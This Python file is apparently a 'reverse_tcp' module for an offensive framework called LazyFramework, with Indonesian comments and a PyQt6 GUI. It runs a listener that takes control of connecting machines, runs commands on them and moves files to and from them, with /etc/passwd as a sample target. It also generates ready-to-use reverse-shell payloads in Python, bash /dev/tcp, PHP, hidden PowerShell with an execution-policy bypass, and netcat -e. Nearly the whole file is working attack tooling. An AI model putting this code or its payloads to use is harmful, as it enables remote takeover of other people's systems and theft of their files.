#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Reverse TCP Module - Fully Integrated with LazyFramework GUI/CLI
Professional version with non-blocking operations
FIXED: Command output capture issue resolved
"""

import socket
import threading
import time
import base64
import random
import os
import re
from datetime import datetime
from pathlib import Path
from PyQt6.QtCore import QObject, pyqtSignal, Qt

MODULE_INFO = {
    "name": "reverse_tcp",
    "description": "Reverse TCP Listener & Payload Generator - Full GUI Integration",
    "author": "LazyFramework Team",
    "license": "GPL v3",
    "platform": "cross-platform",
    "arch": "any",
    "rank": "excellent",
    "dependencies": []
}

OPTIONS = {
    "LHOST": {
        "description": "Local host IP for listener",
        "required": True,
        "default": "0.0.0.0"
    },
    "LPORT": {
        "description": "Local port for listener",
        "required": True,
        "default": "4444"
    },
    "PAYLOAD_TYPE": {
        "description": "python, bash, php, powershell, all",
        "required": False,
        "default": "all"
    },
    "OUTPUT_DIR": {
        "description": "Directory for payloads",
        "required": False,
        "default": "./payloads"
    },
    "DOWNLOAD_DIR": {
        "description": "Directory for downloaded files",
        "required": False,
        "default": "./downloads"
    }
}

# ── Global state ──────────────────────────────────────────────────────────────
_listener_instance = None
_listener_lock     = threading.RLock()
_sessions          = {}          # sid -> ReverseTCPSession
_sessions_lock     = threading.RLock()
_module_running    = False
_module_thread     = None
_session_manager   = None       # active SessionManager instance

# Alias yang dipakai gui.py sync_sessions_from_reverse_tcp()
SESSIONS      = _sessions
SESSIONS_LOCK = _sessions_lock


# ── SessionManager ────────────────────────────────────────────────────────────
class SessionManager(QObject):
    """Thread-safe session manager — pakai signal untuk notif GUI."""

    sessionUpdated     = pyqtSignal()        # UI refresh
    outputReceived     = pyqtSignal(str, str) # (session_id, text)
    guiRefreshRequested = pyqtSignal()       # cross-thread → gui.update_*

    def __init__(self, gui=None):
        super().__init__()
        self.gui = gui
        self._sessions: dict = {}
        self._lock = threading.RLock()

        # Hubungkan guiRefreshRequested ke method GUI saat init
        # QueuedConnection → slot selalu jalan di main thread
        if gui:
            if hasattr(gui, 'update_sessions_ui'):
                self.guiRefreshRequested.connect(
                    gui.update_sessions_ui,
                    Qt.ConnectionType.QueuedConnection
                )
            if hasattr(gui, 'update_session_info'):
                self.guiRefreshRequested.connect(
                    gui.update_session_info,
                    Qt.ConnectionType.QueuedConnection
                )

    # ── CRUD ──────────────────────────────────────────────────
    def add(self, session_id: str, session) -> bool:
        with self._lock:
            self._sessions[session_id] = session
        self._notify_gui(session_id, session)
        self.sessionUpdated.emit()
        return True

    def remove(self, session_id: str) -> bool:
        with self._lock:
            if session_id not in self._sessions:
                return False
            del self._sessions[session_id]

        # Hapus dari _sessions global & gui.sessions
        with _sessions_lock:
            _sessions.pop(session_id, None)

        if self.gui and hasattr(self.gui, 'sessions') and hasattr(self.gui, 'session_lock'):
            with self.gui.session_lock:
                self.gui.sessions.pop(session_id, None)

        self.sessionUpdated.emit()
        self.guiRefreshRequested.emit()
        return True

    def get(self, session_id: str):
        with self._lock:
            return self._sessions.get(session_id)

    def get_all(self) -> dict:
        with self._lock:
            return dict(self._sessions)

    def send_command(self, session_id: str, command: str) -> str:
        session = self.get(session_id)
        if session:
            return session.send_command(command)
        return "Session not found"

    def kill(self, session_id: str) -> bool:
        session = self.get(session_id)
        if session:
            session.close()
            return True
        return False

    # ── GUI notification ──────────────────────────────────────
    def _notify_gui(self, session_id: str, sess):
        """
        Sync session baru ke:
          1. _sessions global (untuk gui.py sync_sessions_from_reverse_tcp)
          2. gui.sessions dict
          3. Emit guiRefreshRequested → update_sessions_ui / update_session_info
             dieksekusi di main thread via QueuedConnection
        """
        # 1. Sync ke modul-level _sessions global
        with _sessions_lock:
            _sessions[session_id] = sess

        # 2. Sync ke gui.sessions
        if self.gui and hasattr(self.gui, 'sessions') and hasattr(self.gui, 'session_lock'):
            try:
                with self.gui.session_lock:
                    if session_id not in self.gui.sessions:
                        self.gui.sessions[session_id] = {
                            'id':       session_id,
                            'type':     'reverse_tcp',
                            'ip':       getattr(sess, 'rhost', 'unknown'),
                            'port':     getattr(sess, 'rport', 'unknown'),
                            'lhost':    getattr(sess, 'lhost', 'unknown'),
                            'lport':    getattr(sess, 'lport', 'unknown'),
                            'os':       getattr(sess, 'os', 'unknown'),
                            'hostname': getattr(sess, 'hostname', 'unknown'),
                            'status':   'alive',
                            'output':   f"[*] Session {session_id} connected\n",
                            'created':  time.strftime("%H:%M:%S"),
                            'socket':   getattr(sess, 'socket', None),
                            'handler':  sess,
                        }
            except Exception as e:
                print(f"[SessionManager] gui.sessions sync error: {e}")

        # 3. Trigger UI refresh (QueuedConnection → main thread)
        self.guiRefreshRequested.emit()

    def update_gui_output(self, session_id: str, text: str):
        """Kirim output session ke GUI secara thread-safe."""
        if not text:
            return
        # outputReceived sudah di-connect ke gui.session_output_signal atau append_session_output
        self.outputReceived.emit(session_id, text)


# ── ReverseTCPSession ─────────────────────────────────────────────────────────
class ReverseTCPSession:
    """Individual session handler dengan improved command handling."""

    def __init__(self, session_id, client_socket, address, host, port,
                 download_dir, session_manager):
        self.id              = session_id
        self.socket          = client_socket
        self.rhost           = address[0]
        self.rport           = address[1]
        self.lhost           = host
        self.lport           = port
        self.download_dir    = Path(download_dir)
        self.session_manager = session_manager
        self.running         = True
        self.os              = "unknown"
        self.hostname        = "unknown"
        self.status          = "alive"
        self.buffer          = ""  # Buffer untuk partial reads

        self.session_dir = self.download_dir / session_id
        self.session_dir.mkdir(parents=True, exist_ok=True)

        self._detect_os()

    def _detect_os(self):
        """Detect target OS dan hostname."""
        try:
            self.socket.send(b"uname -a 2>/dev/null || echo WINDOWS\r\n")
            time.sleep(0.5)
            self.socket.settimeout(2)
            data = self.socket.recv(4096).decode('utf-8', errors='ignore')
            low = data.lower()
            if 'linux' in low:
                self.os = 'linux'
            elif 'windows' in low:
                self.os = 'windows'
            elif 'darwin' in low or 'mac' in low:
                self.os = 'macos'

            # Coba dapatkan hostname
            self.socket.send(b"hostname\r\n")
            time.sleep(0.3)
            h = self.socket.recv(1024).decode('utf-8', errors='ignore').strip()
            if h:
                self.hostname = h.split('\n')[-1].strip()

            self.socket.settimeout(None)
        except Exception:
            try:
                self.socket.settimeout(None)
            except Exception:
                pass

    def handle(self):
        """Main session handler — runs in daemon thread."""
        try:
            self.socket.send(b"\n[+] Connected to LazyFramework\n")
            while self.running:
                try:
                    self.socket.settimeout(1.0)
                    data = self.socket.recv(4096)
                    if not data:
                        break
                    if data.strip():
                        decoded = data.decode('utf-8', errors='ignore')
                        self.session_manager.update_gui_output(self.id, decoded)
                except socket.timeout:
                    continue
                except Exception:
                    break
        except Exception:
            pass
        finally:
            self.close()

    def send_command(self, command: str) -> str:
        """Execute command on target - IMPROVED VERSION dengan response capture yang reliable"""
        if not self.running:
            return "Session closed"
        
        try:
            cmd = command.strip()

            # Handle built-in commands
            if cmd == 'help':
                return self._help()
            elif cmd == 'exit':
                self.close()
                return "[*] Session closed"
            elif cmd.startswith('upload '):
                return self._upload(cmd)
            elif cmd.startswith('download '):
                return self._download(cmd)

            # Send command dengan newline
            try:
                self.socket.send((cmd + "\n").encode())
            except socket.error as e:
                return f"Send error: {e}"
            
            # Beri waktu untuk shell memproses command
            time.sleep(0.3)
            
            # Baca response dengan timeout
            self.socket.settimeout(2.0)
            
            # Baca semua output yang tersedia
            output = ""
            try:
                while True:
                    try:
                        data = self.socket.recv(8192).decode('utf-8', errors='ignore')
                        if not data:
                            break
                        output += data
                        # Jika data yang diterima kurang dari buffer size, 
                        # kemungkinan sudah end of response
                        if len(data) < 8192:
                            # Cek apakah masih ada data dalam 100ms
                            time.sleep(0.1)
                            # Gunakan select untuk cek data tersisa
                            import select
                            ready, _, _ = select.select([self.socket], [], [], 0.05)
                            if not ready:
                                break
                    except socket.timeout:
                        break
            except Exception as e:
                print(f"Read error in send_command: {e}")
            finally:
                self.socket.settimeout(None)
            
            # Bersihkan output dari echo command dan prompt
            if output:
                output = self._clean_output(output, cmd)
            
            # Update GUI output via signal
            final_output = output if output else "(no output)"
            if final_output != "(no output)":
                self.session_manager.update_gui_output(self.id, final_output + "\n")
            
            return final_output

        except socket.timeout:
            return "Command timeout - no response received"
        except socket.error as e:
            return f"Socket error: {e}"
        except Exception as e:
            return f"Error: {e}"

    def _clean_output(self, output: str, command: str) -> str:
        """Bersihkan output dari echo command dan shell prompt."""
        lines = output.split('\n')
        cleaned_lines = []
        
        for line in lines:
            line_clean = line.rstrip('\r')
            
            # Skip empty lines at the beginning
            if not cleaned_lines and not line_clean:
                continue
            
            # Skip the echoed command (with or without prompt)
            if line_clean == command:
                continue
            
            # Skip lines that contain the command with typical shell prompts
            if command in line_clean and any(p in line_clean for p in ['$ ', '# ', '> ', 'PS ']):
                # Hanya skip jika commandnya sendirian di line tersebut
                if line_clean.strip().endswith(command):
                    continue
            
            # Skip lines that are just shell prompts
            if line_clean in ['$', '#', '>', '$ ', '# ', '> ', '']:
                continue
            
            # Skip common prompt patterns (user@host:path$ or similar)
            if re.match(r'^[\w@-]+[:\w/]*[\\$#>\s]*$', line_clean) and len(line_clean) < 50:
                # Cek apakah ini prompt atau actual output
                if not any(c.isalpha() for c in line_clean.replace('$', '').replace('#', '').replace('>', '').strip()):
                    continue
            
            # Windows PowerShell prompt
            if line_clean.startswith('PS ') and line_clean.endswith('>'):
                continue
            
            cleaned_lines.append(line_clean)
        
        # Join kembali
        result = '\n'.join(cleaned_lines).strip()
        
        # Hapus trailing newlines berlebih
        while result.endswith('\n\n'):
            result = result[:-1]
        
        return result

    def _read_output(self, timeout: float = 2) -> str:
        """Read all available output from socket."""
        output = ""
        self.socket.settimeout(timeout)
        try:
            while True:
                data = self.socket.recv(8192).decode('utf-8', errors='ignore')
                if not data:
                    break
                output += data
                if len(data) < 8192:
                    break
        except socket.timeout:
            pass
        except Exception:
            pass
        finally:
            self.socket.settimeout(None)
        return output.strip()

    def _upload(self, cmd: str) -> str:
        parts = cmd.split()
        if len(parts) < 2:
            return "Usage: upload <local_file> [remote_path]"
        local_file  = parts[1]
        remote_file = parts[2] if len(parts) >= 3 else Path(local_file).name
        local_path  = Path(local_file)
        if not local_path.exists():
            return f"[-] File not found: {local_file}"
        with open(local_path, 'rb') as f:
            b64_data = base64.b64encode(f.read()).decode()
        size = local_path.stat().st_size
        
        # Gunakan Python one-liner yang lebih reliable
        code = f'python3 -c "import base64;open(\'{remote_file}\',\'wb\').write(base64.b64decode(\'{b64_data}\'));print(\'UPLOAD_SUCCESS\')"'
        self.socket.send((code + "\n").encode())
        time.sleep(2)
        output = self._read_output()
        if 'UPLOAD_SUCCESS' in output:
            return f"[+] Uploaded: {local_file} -> {remote_file} ({size} bytes)"
        return "[-] Upload failed"

    def _download(self, cmd: str) -> str:
        parts = cmd.split()
        if len(parts) < 2:
            return "Usage: download <remote_file> [local_path]"
        remote_file = parts[1]
        local_file  = parts[2] if len(parts) >= 3 else self.session_dir / Path(remote_file).name
        
        # Gunakan Python one-liner yang lebih reliable
        code = f'python3 -c "import base64;print(base64.b64encode(open(\'{remote_file}\',\'rb\').read()).decode())"'
        self.socket.send((code + "\n").encode())
        time.sleep(2)
        output = self._read_output(timeout=5)
        
        if output and 'Traceback' not in output and 'FileNotFoundError' not in output:
            try:
                # Bersihkan output dari prompt dan echo
                clean_output = output.strip()
                # Cari base64 string yang valid
                b64_match = re.search(r'^[A-Za-z0-9+/=]+$', clean_output, re.MULTILINE)
                if b64_match:
                    b64_data = b64_match.group(0)
                    data = base64.b64decode(b64_data)
                    Path(local_file).write_bytes(data)
                    return f"[+] Downloaded: {remote_file} -> {local_file} ({len(data)} bytes)"
                else:
                    # Coba langsung decode seluruh output
                    data = base64.b64decode(clean_output)
                    Path(local_file).write_bytes(data)
                    return f"[+] Downloaded: {remote_file} -> {local_file} ({len(data)} bytes)"
            except Exception as e:
                return f"[-] Download failed: {e}"
        return f"[-] File not found or inaccessible: {remote_file}"

    def _help(self) -> str:
        return """
╔══════════════════════════════════════════════════════════════╗
║                    LZF Shell Commands                        ║
╠══════════════════════════════════════════════════════════════╣
║  help                 - Show this help                       ║
║  exit                 - Close session                        ║
║  upload <file>        - Upload file to target                ║
║  download <file>      - Download file from target            ║
║  <any command>        - Execute on target                    ║
╠══════════════════════════════════════════════════════════════╣
║  Examples:                                                   ║
║    whoami, ls -la, cat /etc/passwd                           ║
║    upload exploit.py                                         ║
║    download /etc/passwd                                      ║
╚══════════════════════════════════════════════════════════════╝
"""

    def close(self):
        self.running = False
        self.status  = "closed"
        try:
            self.socket.close()
        except Exception:
            pass
        self.session_manager.remove(self.id)


# ── ReverseTCPListener ────────────────────────────────────────────────────────
class ReverseTCPListener:
    """Accept incoming connections dan spawn session per client."""

    def __init__(self, host, port, download_dir, session_manager):
        self.host            = host
        self.port            = port
        self.download_dir    = download_dir
        self.session_manager = session_manager
        self.running         = False
        self.socket          = None
        self.thread          = None

    def start(self):
        self.running = True
        self.thread  = threading.Thread(target=self._run, daemon=True)
        self.thread.start()
        return True

    def stop(self):
        self.running = False
        if self.socket:
            try:
                self.socket.close()
            except Exception:
                pass

    def _run(self):
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.socket.bind((self.host, self.port))
            self.socket.listen(5)

            while self.running:
                try:
                    self.socket.settimeout(1.0)
                    client, addr = self.socket.accept()

                    session_id = f"sess_{int(time.time())}_{random.randint(1000, 9999)}"
                    session    = ReverseTCPSession(
                        session_id, client, addr,
                        self.host, self.port,
                        self.download_dir, self.session_manager
                    )

                    self.session_manager.add(session_id, session)

                    t = threading.Thread(target=session.handle, daemon=True)
                    t.start()

                except socket.timeout:
                    continue
                except Exception:
                    if self.running:
                        pass

        except Exception:
            pass
        finally:
            self.running = False


# ── Helpers ───────────────────────────────────────────────────────────────────
def _emit_output(gui, text: str):
    """
    Thread-safe output emission.
    Pakai console_output_signal kalau ada, supaya tidak sentuh QTextEdit langsung.
    """
    if not gui or not text:
        return
    try:
        if hasattr(gui, 'console_output_signal'):
            gui.console_output_signal.emit(text)
        elif hasattr(gui, 'append_output'):
            # append_output di gui.py sudah punya _safe_append signal,
            # jadi aman dipanggil dari thread manapun
            gui.append_output(text)
        else:
            print(text)
    except Exception:
        print(text)


def generate_payloads(host, port, payload_type, output_dir) -> dict:
    """Generate semua payload dan simpan ke disk."""
    output_path = Path(output_dir)
    output_path.mkdir(parents=True, exist_ok=True)

    payloads = {
        "python": f'''#!/usr/bin/env python3
import socket, os, pty
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("{host}", {port}))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("/bin/bash")
''',
        "bash":       f'bash -i >& /dev/tcp/{host}/{port} 0>&1',
        "php":        f'<?php $sock=fsockopen("{host}",{port});exec("/bin/sh -i <&3 >&3 2>&3"); ?>',
        "powershell": (
            f'powershell -NoP -NonI -W Hidden -Exec Bypass -Command "'
            f'$client=New-Object System.Net.Sockets.TCPClient(\'{host}\',{port});'
            f'$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{{0}};'
            f'while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){{'
            f'$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);'
            f'$sendback=(iex $data 2>&1|Out-String);'
            f'$sendbyte=([text.encoding]::ASCII).GetBytes($sendback);'
            f'$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"'
        ),
        "netcat": f'nc -e /bin/sh {host} {port}',
    }

    if payload_type != 'all':
        payloads = {k: v for k, v in payloads.items() if k == payload_type}

    saved_files = {}
    for name, code in payloads.items():
        ext      = ".py" if name == "python" else ".txt"
        filename = output_path / f"reverse_{name}_{host}_{port}{ext}"
        filename.write_text(code.strip())
        if name in ("python", "bash"):
            try:
                filename.chmod(0o755)
            except Exception:
                pass
        saved_files[name] = str(filename)

    return saved_files


# ── Module runner ─────────────────────────────────────────────────────────────
def _run_module(gui, host, port, payload_type, output_dir, download_dir):
    global _listener_instance, _session_manager

    _emit_output(gui, "\n" + "=" * 70)
    _emit_output(gui, "  REVERSE TCP MODULE")
    _emit_output(gui, "=" * 70)
    _emit_output(gui, f"\n[*] LHOST: {host}")
    _emit_output(gui, f"[*] LPORT: {port}")
    _emit_output(gui, f"[*] Payload: {payload_type}")
    _emit_output(gui, f"[*] Output: {output_dir}")

    _emit_output(gui, "\n" + "=" * 70)
    _emit_output(gui, "  PAYLOADS (Copy to target)")
    _emit_output(gui, "=" * 70)

    payloads = generate_payloads(host, port, payload_type, output_dir)
    for name, path in payloads.items():
        _emit_output(gui, f"\n┌─[{name.upper()}]")
        _emit_output(gui, f"└──╼ Saved: {path}")

    _emit_output(gui, "\n" + "=" * 70)
    _emit_output(gui, "  INSTRUCTIONS")
    _emit_output(gui, "=" * 70)
    _emit_output(gui, """
1. Listener auto-starts in background
2. Copy payload to target and execute
3. Sessions appear in GUI Sessions tab
4. Click session to interact
5. Commands: help, exit, upload, download
""")
    _emit_output(gui, "=" * 70)

    # Buat SessionManager dan hubungkan outputReceived ke GUI
    session_manager = SessionManager(gui)
    _session_manager = session_manager

    if gui and hasattr(gui, 'session_output_signal'):
        session_manager.outputReceived.connect(
            gui.session_output_signal.emit,
            Qt.ConnectionType.QueuedConnection
        )

    with _listener_lock:
        _listener_instance = ReverseTCPListener(host, port, download_dir, session_manager)
        _listener_instance.start()

    _emit_output(gui, f"\n[+] Listener started on {host}:{port}")
    _emit_output(gui, "[*] Waiting for connections...\n")

    while _module_running:
        time.sleep(0.5)

    # Cleanup
    with _listener_lock:
        if _listener_instance:
            _listener_instance.stop()
            _listener_instance = None

    _session_manager = None
    _emit_output(gui, "\n[+] Listener stopped")


# ── Public entry points ───────────────────────────────────────────────────────
def run(session, options=None):
    """Main entry point — dipanggil oleh framework."""
    global _module_running, _module_thread

    if options is None:
        options = {}

    host         = options.get('LHOST', '0.0.0.0')
    port         = int(options.get('LPORT', 4444))
    payload_type = options.get('PAYLOAD_TYPE', 'all')
    output_dir   = options.get('OUTPUT_DIR', './payloads')
    download_dir = options.get('DOWNLOAD_DIR', './downloads')

    Path(output_dir).mkdir(parents=True, exist_ok=True)
    Path(download_dir).mkdir(parents=True, exist_ok=True)

    gui = session.get('gui_instance', None)

    if _module_running:
        _emit_output(gui, "[!] Module already running, stopping first...")
        stop()
        time.sleep(1)

    _module_running = True
    _module_thread  = threading.Thread(
        target=_run_module,
        args=(gui, host, port, payload_type, output_dir, download_dir),
        daemon=True
    )
    _module_thread.start()
    return True


def stop():
    """Stop module — dipanggil framework saat 'back'."""
    global _module_running, _listener_instance

    _module_running = False

    with _listener_lock:
        if _listener_instance:
            _listener_instance.stop()
            _listener_instance = None

    if _module_thread and _module_thread.is_alive():
        _module_thread.join(timeout=2)


# ── Helper functions untuk external calls ─────────────────────────────────────
def get_sessions() -> dict:
    with _sessions_lock:
        return dict(_sessions)


def send_command_to_session(session_id: str, command: str) -> str:
    if _session_manager:
        return _session_manager.send_command(session_id, command)
    with _sessions_lock:
        if session_id in _sessions:
            return _sessions[session_id].send_command(command)
    return "Session not found"


# Backward-compat alias
send_command = send_command_to_session


def kill_session(session_id: str) -> bool:
    if _session_manager:
        return _session_manager.kill(session_id)
    with _sessions_lock:
        if session_id in _sessions:
            _sessions[session_id].close()
            return True
    return False